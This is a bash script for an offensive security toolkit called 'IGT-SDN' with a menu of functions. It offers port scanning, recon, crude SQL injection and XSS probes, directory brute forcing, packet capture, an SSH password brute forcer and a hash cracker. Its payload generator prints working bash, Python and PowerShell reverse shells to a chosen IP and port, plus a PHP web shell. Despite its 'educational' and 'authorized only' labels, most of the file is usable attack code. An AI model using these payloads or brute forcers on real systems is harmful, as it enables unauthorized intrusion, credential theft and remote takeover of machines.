#!/bin/bash

# IGT-SDN - Integrated Security Testing Tool
# Created for educational purposes only

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Display banner
display_banner() {
    clear
    echo -e "${GREEN}"
    echo '╔══════════════════════════════════════════╗'
    echo '║ ██╗ ██████╗ ████████╗   ███████╗██████╗ ███╗   ██╗ ║'
    echo '║ ██║██╔════╝ ╚══██╔══╝   ██╔════╝██╔══██╗████╗  ██║ ║'
    echo '║ ██║██║  ███╗   ██║█████╗██║     ██║  ██║██╔██╗ ██║ ║'
    echo '║ ██║██║   ██║   ██║╚════╝██║     ██║  ██║██║╚██╗██║ ║'
    echo '║ ██║╚██████╔╝   ██║      ███████╗██████╔╝██║ ╚████║ ║'
    echo '║ ╚═╝ ╚═════╝    ╚═╝      ╚══════╝╚═════╝ ╚═╝  ╚═══╝ ║'
    echo '╠══════════════════════════════════════════╣'
    echo '║    I N T E G R A T E D   S E C U R I T Y ║'
    echo '║      T E S T I N G   F R A M E W O R K   ║'
    echo '╚══════════════════════════════════════════╝'
    echo -e "${NC}"
    echo -e "${CYAN}=================================================${NC}"
    echo -e "${RED}⚠️  FOR AUTHORIZED TESTING ONLY ⚠️${NC}"
    echo -e "${CYAN}=================================================${NC}"
    echo ""
}

# Function to display menu
show_menu() {
    echo -e "${PURPLE}"
    echo "╔══════════════════════════════════════════╗"
    echo "║              IGT-SDN MAIN MENU           ║"
    echo "╠══════════════════════════════════════════╣"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 1 | Port Scanner                    | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 2 | Information Gathering           | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 3 | Vulnerability Scanner           | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 4 | Directory Brute Forcer          | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 5 | Network Monitor                 | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 6 | Payload Generator               | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 7 | Multi-Function Scanner          | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 8 | SSH Bruteforce (Educational)    | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 9 | Hash Cracker (Educational)      | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  |10 | Wireless Security Scanner       | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "║  | 0 | Exit                            | ║"
    echo "║  +---+---------------------------------+ ║"
    echo "╚══════════════════════════════════════════╝"
    echo -e "${NC}"
}

# Active shell session with root@IGT-SDN prompt
active_shell_prompt() {
    local current_time=$(date '+%Y-%m-%d %H:%M:%S')
    echo -e "${GREEN}┌──[${RED}root@IGT-SDN${GREEN}]─[${YELLOW}$current_time${GREEN}]${NC}"
    echo -e "${GREEN}└─\$ ${NC}"
}

# Port Scanner Function
port_scanner() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Starting Port Scanner${NC}"
    read -p "Enter target IP/hostname: " target
    read -p "Enter port range (e.g., 1-1000): " port_range
    
    start_port=$(echo $port_range | cut -d'-' -f1)
    end_port=$(echo $port_range | cut -d'-' -f2)
    
    echo -e "${BLUE}[*] Scanning $target from port $start_port to $end_port${NC}"
    echo -e "${CYAN}[*] This may take a while...${NC}"
    
    open_ports=0
    for port in $(seq $start_port $end_port); do
        (timeout 1 bash -c "echo >/dev/tcp/$target/$port" 2>/dev/null) &&
        {
            echo -e "${GREEN}[+] Port $port: OPEN${NC}"
            ((open_ports++))
        } 
    done
    echo -e "${YELLOW}[*] Scan completed. Found $open_ports open ports.${NC}"
}

# Information Gathering Function
info_gathering() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Starting Information Gathering${NC}"
    read -p "Enter target domain: " domain
    
    echo -e "${BLUE}[*] WHOIS Information:${NC}"
    whois $domain | head -30
    
    echo -e "${BLUE}[*] DNS Information:${NC}"
    nslookup $domain
    
    echo -e "${BLUE}[*] DNS Records:${NC}"
    dig $domain ANY +short
    
    echo -e "${BLUE}[*] Traceroute:${NC}"
    traceroute $domain 2>/dev/null || tracepath $domain 2>/dev/null
}

# Vulnerability Scanner Function
vuln_scanner() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Starting Basic Vulnerability Scan${NC}"
    read -p "Enter target URL: " url
    
    echo -e "${BLUE}[*] Testing for SQL Injection:${NC}"
    response=$(curl -s "$url' OR '1'='1")
    if echo "$response" | grep -qi "error\|sql\|mysql\|syntax"; then
        echo -e "${RED}[!] Possible SQL Injection vulnerability detected${NC}"
    else
        echo -e "${GREEN}[+] No SQL Injection indicators found${NC}"
    fi
    
    echo -e "${BLUE}[*] Testing for XSS:${NC}"
    response=$(curl -s "$url<script>alert('XSS')</script>")
    if echo "$response" | grep -qi "script"; then
        echo -e "${RED}[!] Possible XSS vulnerability detected${NC}"
    else
        echo -e "${GREEN}[+] No XSS indicators found${NC}"
    fi
    
    echo -e "${BLUE}[*] Checking HTTP Security Headers:${NC}"
    curl -I -s $url | grep -i "security\|x-frame\|x-content-type\|csp"
}

# Directory Brute Forcer Function
dir_bruteforcer() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Starting Directory Brute Force${NC}"
    read -p "Enter target URL: " site
    read -p "Enter path to wordlist: " wordlist
    
    if [ ! -f "$wordlist" ]; then
        echo -e "${YELLOW}[*] Creating basic wordlist...${NC}"
        cat > temp_wordlist.txt << EOF
admin
login
dashboard
config
backup
test
api
images
css
js
uploads
files
database
EOF
        wordlist="temp_wordlist.txt"
    fi
    
    echo -e "${BLUE}[*] Starting directory discovery on $site${NC}"
    count=0
    while read dir; do
        response=$(curl -s -o /dev/null -w "%{http_code}" "$site/$dir")
        case $response in
            200)
                echo -e "${GREEN}[+] Found: $site/$dir (Status: $response)${NC}"
                ((count++))
                ;;
            403)
                echo -e "${YELLOW}[!] Access Forbidden: $site/$dir (Status: $response)${NC}"
                ;;
            301|302)
                echo -e "${BLUE}[→] Redirect: $site/$dir (Status: $response)${NC}"
                ;;
        esac
    done < "$wordlist"
    echo -e "${YELLOW}[*] Scan completed. Found $count accessible directories.${NC}"
    
    if [ "$wordlist" == "temp_wordlist.txt" ]; then
        rm temp_wordlist.txt
    fi
}

# Network Monitor Function
network_monitor() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Starting Network Monitor${NC}"
    interface=$(ip route | grep default | awk '{print $5}' 2>/dev/null)
    
    if [ -z "$interface" ]; then
        echo -e "${RED}[!] Could not detect default interface${NC}"
        read -p "Enter network interface: " interface
    else
        echo -e "${BLUE}[*] Monitoring interface: $interface${NC}"
    fi
    
    echo -e "${RED}[!] Press Ctrl+C to stop monitoring${NC}"
    echo -e "${CYAN}[*] Starting packet capture...${NC}"
    tcpdump -i $interface -n -c 50
}

# Payload Generator Function
payload_generator() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Payload Generator${NC}"
    echo -e "${CYAN}+---+-----------------------------+"
    echo -e "| 1 | Bash Reverse Shell         |"
    echo -e "+---+-----------------------------+"
    echo -e "| 2 | Python Reverse Shell       |"
    echo -e "+---+-----------------------------+"
    echo -e "| 3 | PHP Web Shell              |"
    echo -e "+---+-----------------------------+"
    echo -e "| 4 | Netcat Listener            |"
    echo -e "+---+-----------------------------+"
    echo -e "| 5 | Windows Reverse Shell      |"
    echo -e "+---+-----------------------------+${NC}"
    
    read -p "Select payload type: " payload_type
    
    case $payload_type in
        1)
            read -p "Enter IP address: " ip
            read -p "Enter port: " port
            echo -e "${GREEN}[+] Bash Reverse Shell:${NC}"
            echo "bash -i >& /dev/tcp/$ip/$port 0>&1"
            ;;
        2)
            read -p "Enter IP address: " ip
            read -p "Enter port: " port
            echo -e "${GREEN}[+] Python Reverse Shell:${NC}"
            echo "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$ip\",$port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
            ;;
        3)
            echo -e "${GREEN}[+] PHP Web Shell:${NC}"
            echo '<?php system($_GET["cmd"]); ?>'
            echo -e "${YELLOW}[*] Usage: http://target.com/shell.php?cmd=whoami${NC}"
            ;;
        4)
            read -p "Enter port: " port
            echo -e "${GREEN}[+] Netcat Listener:${NC}"
            echo "nc -lvnp $port"
            ;;
        5)
            read -p "Enter IP address: " ip
            read -p "Enter port: " port
            echo -e "${GREEN}[+] Windows Reverse Shell:${NC}"
            echo "powershell -nop -c \"\$client = New-Object System.Net.Sockets.TCPClient('$ip',$port);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0,\$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> ';\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()\""
            ;;
        *)
            echo -e "${RED}[!] Invalid selection${NC}"
            ;;
    esac
}

# Multi-Function Scanner
multi_scanner() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Multi-Function Scanner${NC}"
    read -p "Enter target IP/hostname: " target
    
    echo -e "${BLUE}[*] Running comprehensive scan...${NC}"
    
    # Ping check
    echo -e "${CYAN}[*] Checking host availability...${NC}"
    ping -c 2 $target && echo -e "${GREEN}[+] Host is alive${NC}" || echo -e "${RED}[!] Host may be down${NC}"
    
    # Check if nmap is available
    if command -v nmap &> /dev/null; then
        echo -e "${CYAN}[*] Running Nmap quick scan...${NC}"
        nmap -sS -T4 $target
    else
        echo -e "${RED}[!] Nmap not found. Using basic port scan.${NC}"
        for port in 21 22 23 25 53 80 110 135 139 143 443 445 993 995 3306 3389; do
            timeout 1 bash -c "echo >/dev/tcp/$target/$port" 2>/dev/null &&
            echo -e "${GREEN}[+] Port $port: OPEN${NC}" ||
            echo -e "${RED}[-] Port $port: CLOSED${NC}"
        done
    fi
}

# SSH Bruteforce (Educational)
ssh_bruteforce() {
    active_shell_prompt
    echo -e "${YELLOW}[+] SSH Bruteforce (Educational Purpose)${NC}"
    echo -e "${RED}[!] WARNING: This is for educational use only!${NC}"
    read -p "Enter target IP: " target
    read -p "Enter username: " username
    read -p "Enter path to password list: " passlist
    
    if [ ! -f "$passlist" ]; then
        echo -e "${RED}[!] Password list not found!${NC}"
        return 1
    fi
    
    echo -e "${CYAN}[*] Starting SSH bruteforce...${NC}"
    tried=0
    while read password; do
        ((tried++))
        sshpass -p "$password" ssh -o ConnectTimeout=5 -o StrictHostKeyChecking=no $username@$target exit 2>/dev/null
        if [ $? -eq 0 ]; then
            echo -e "${GREEN}[+] Password found: $password${NC}"
            break
        else
            echo -e "${RED}[-] Attempt $tried: Failed${NC}"
        fi
    done < "$passlist"
}

# Hash Cracker (Educational)
hash_cracker() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Hash Cracker (Educational)${NC}"
    echo -e "${CYAN}+---+-----------------------------+"
    echo -e "| 1 | MD5 Hash Cracker           |"
    echo -e "+---+-----------------------------+"
    echo -e "| 2 | SHA1 Hash Cracker          |"
    echo -e "+---+-----------------------------+"
    echo -e "| 3 | SHA256 Hash Cracker        |"
    echo -e "+---+-----------------------------+${NC}"
    
    read -p "Select hash type: " hash_type
    read -p "Enter hash: " hash_value
    read -p "Enter path to wordlist: " wordlist
    
    if [ ! -f "$wordlist" ]; then
        echo -e "${RED}[!] Wordlist not found!${NC}"
        return 1
    fi
    
    echo -e "${CYAN}[*] Starting hash cracking...${NC}"
    found=0
    while read password; do
        case $hash_type in
            1)
                hash=$(echo -n "$password" | md5sum | awk '{print $1}')
                ;;
            2)
                hash=$(echo -n "$password" | sha1sum | awk '{print $1}')
                ;;
            3)
                hash=$(echo -n "$password" | sha256sum | awk '{print $1}')
                ;;
        esac
        
        if [ "$hash" == "$hash_value" ]; then
            echo -e "${GREEN}[+] Password found: $password${NC}"
            found=1
            break
        fi
    done < "$wordlist"
    
    if [ $found -eq 0 ]; then
        echo -e "${RED}[-] Password not found in wordlist${NC}"
    fi
}

# Wireless Security Scanner
wireless_scanner() {
    active_shell_prompt
    echo -e "${YELLOW}[+] Wireless Security Scanner${NC}"
    
    if [ "$(id -u)" -ne 0 ]; then
        echo -e "${RED}[!] This feature requires root privileges${NC}"
        return 1
    fi
    
    echo -e "${CYAN}[*] Scanning for wireless networks...${NC}"
    
    # Check for wireless tools
    if command -v iwlist &> /dev/null; then
        iwlist scan 2>/dev/null | grep -E "ESSID|Channel|Encryption"
    elif command -v nmcli &> /dev/null; then
        nmcli dev wifi list
    else
        echo -e "${RED}[!] No wireless tools found (iwlist/nmcli)${NC}"
    fi
}

# Main function
main() {
    while true; do
        display_banner
        show_menu
        active_shell_prompt
        read -p "Select an option: " choice
        
        case $choice in
            1) port_scanner ;;
            2) info_gathering ;;
            3) vuln_scanner ;;
            4) dir_bruteforcer ;;
            5) network_monitor ;;
            6) payload_generator ;;
            7) multi_scanner ;;
            8) ssh_bruteforce ;;
            9) hash_cracker ;;
            10) wireless_scanner ;;
            0)
                echo -e "${GREEN}[+] Thank you for using IGT-SDN. Goodbye!${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Invalid option. Please try again.${NC}"
                ;;
        esac
        
        echo ""
        read -p "Press Enter to return to main menu..."
    done
}

# Check dependencies
check_dependencies() {
    local deps=("curl")
    local missing=()
    
    for dep in "${deps[@]}"; do
        if ! command -v $dep &> /dev/null; then
            missing+=("$dep")
        fi
    done
    
    if [ ${#missing[@]} -ne 0 ]; then
        echo -e "${YELLOW}[!] Missing dependencies: ${missing[*]}${NC}"
        echo -e "${YELLOW}[!] Some features may not work properly${NC}"
        read -p "Press Enter to continue..."
    fi
}

# Initialization
if [ "$(id -u)" -eq 0 ]; then
    echo -e "${GREEN}[+] Running with root privileges${NC}"
else
    echo -e "${YELLOW}[!] Some features may require root privileges${NC}"
fi

check_dependencies
main
